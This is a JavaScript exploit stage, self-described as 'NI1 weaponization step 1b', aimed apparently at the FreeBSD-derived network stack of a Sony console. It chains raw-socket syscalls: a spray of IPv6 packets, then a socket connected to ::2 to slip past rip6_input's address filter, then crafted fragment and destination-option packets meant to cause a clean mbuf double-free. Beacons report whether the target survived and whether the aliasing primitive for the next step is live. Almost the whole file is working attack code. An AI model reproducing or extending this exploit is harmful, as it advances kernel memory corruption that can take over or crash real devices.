// ⚠ DESTRUCTIVE — NI1 weaponization step 1b: force the CLEAN m_freem fork under direct netisr dispatch.
// Previous (net_ni1_surv.js) closed the carrier after sendto and still panicked => direct dispatch: the
// free fires inside sendto(F2) while a matching raw socket is open, so rip6_input hits sbappendaddr.
// Fix: at free time the ONLY open raw6 socket is the carrier, and it is CONNECTed to ::2 so rip6_input's
// faddr filter (src ::1 != faddr ::2) excludes it -> no match -> plain m_freem -> the mbuf is double-listed.
//   spray via a SEPARATE raw6 socket, CLOSE it, then connect the carrier and fire the trigger through it.
//   - LIVE getpid=<nonzero> => SURVIVED: clean double-free took (aliasing primitive live) -> build step 2.
//   - f1/f2 = -1            => connected-raw sendto was rejected (EISCONN); need a different no-match trick.
//   - silence              => still panic: the clean double-free itself trips Sony UMA integrity => DoS-only.
// Beacons: NSV2.

const NSV_L1 = 40;
const SYS_SOCKET = 0x61;
const SYS_CONNECT = 0x62;
const SYS_SENDTO = 0x85;
const SYS_CLOSE = 0x6;
const SYS_NANOSLEEP = 0xf0;
const SYS_GETPID = 0x14;
const NSV_SOCK_RAW = 3;
const NSV_ICMPV6 = 58;
const NSV_DST = 60;
const NSV_FRAG = 44;
const NSV_SPRAY = 56;

function n2_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}
function n2_put(bytes) {
  const p = malloc(bytes.length);
  for (let i = 0; i < bytes.length; i++) write8(p + i, bytes[i]);
  return p;
}
function n2_sin6(lastByte) {
  const s = malloc(28);
  write8(s + 0, 28); write8(s + 1, AF_INET6); write8(s + 23, lastByte);
  return s;
}
function n2_fragh(nxt, off8, more, id) {
  const ol = (off8 << 3) | (more ? 1 : 0);
  return [nxt, 0, (ol >> 8) & 0xff, ol & 0xff, (id >>> 24) & 0xff, (id >>> 16) & 0xff, (id >>> 8) & 0xff, id & 0xff];
}
function n2_padn(n) { const o = [1, n - 2]; for (let i = 0; i < n - 2; i++) o.push(0); return o; }

let n2 = null;

function poc_run() {
  const dst1 = n2_sin6(1);   // ::1 (loopback target)
  const dst2 = n2_sin6(2);   // ::2 (bogus connect peer -> faddr filter)
  const calls = [];
  let slot = 1;
  const push = (c) => { calls.push(c); return slot++; };

  // --- spray socket Ssp (closed before the trigger so it can't match) ---
  const ssp = n2_syscall(SYS_SOCKET, [AF_INET6, NSV_SOCK_RAW, 0]);
  push(ssp);
  const body = [59, 0].concat(n2_padn(6));
  while (body.length < 96) body.push(0x3b);
  body[92] = 0x3b; body[93] = 0x00; body[94] = 0x00; body[95] = 0x00;
  const sprayBuf = n2_put(body);
  const sspFwd = [];
  for (let i = 0; i < NSV_SPRAY; i++) {
    const s = n2_syscall(SYS_SENDTO, [0, sprayBuf, body.length, 0, dst1, 28]); push(s); sspFwd.push({ to: s, arg: 0 });
  }
  const sspClose = n2_syscall(SYS_CLOSE, [0]); push(sspClose); sspFwd.push({ to: sspClose, arg: 0 });
  ssp.forward = sspFwd;

  // --- carrier Sc, connected to ::2 so rip6_input's faddr filter skips it at free time ---
  const sc = n2_syscall(SYS_SOCKET, [AF_INET6, NSV_SOCK_RAW, 0]);
  push(sc);
  const conn = n2_syscall(SYS_CONNECT, [0, dst2, 28]);
  const sl_conn = push(conn);

  const L1 = NSV_L1;
  const hbh = [NSV_FRAG, 0].concat(n2_padn(6));
  const id = 0x4e490000 | (L1 & 0xffff);
  const dopt = [NSV_FRAG, (L1 >> 3) - 1].concat(n2_padn(L1 - 2));
  const innerFrag = n2_fragh(NSV_ICMPV6, 0, true, 0x7a7a0000 | L1);
  const echo = [128, 0, 0, 0, 0x33, 0x33, 0, 1].concat(new Array(24).fill(0x41));
  const f1 = n2_put(hbh.concat(n2_fragh(NSV_DST, 0, true, id), dopt));
  const f2 = n2_put(hbh.concat(n2_fragh(NSV_DST, L1 >> 3, false, id), innerFrag, echo));
  const c1 = n2_syscall(SYS_SENDTO, [0, f1, 8 + 8 + dopt.length, 0, dst1, 28]);
  const c2 = n2_syscall(SYS_SENDTO, [0, f2, 8 + 8 + innerFrag.length + echo.length, 0, dst1, 28]);
  const sl1 = push(c1); const sl2 = push(c2);
  sc.forward = [{ to: conn, arg: 0 }, { to: c1, arg: 0 }, { to: c2, arg: 0 }];

  const ts = malloc(16); write64(ts, 0); write64(ts + 8, 120000000);
  push(n2_syscall(SYS_NANOSLEEP, [ts, 0]));
  const live = push(n2_syscall(SYS_GETPID, []));

  n2 = { L1, sl_conn, sl1, sl2, liveSlot: live };
  return calls;
}

function n2_res(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!n2) { beacon('NSV2', 'state missing'); flush_beacons(); return; }
  beacon('NSV2', `L1=${n2.L1} connect=${n2_res(n2.sl_conn)} f1=${n2_res(n2.sl1)} f2=${n2_res(n2.sl2)} LIVE getpid=${n2_res(n2.liveSlot)} (nonzero => SURVIVED clean double-free; f1/f2=-1 => EISCONN; silence => UMA panic)`);
  flush_beacons();
}
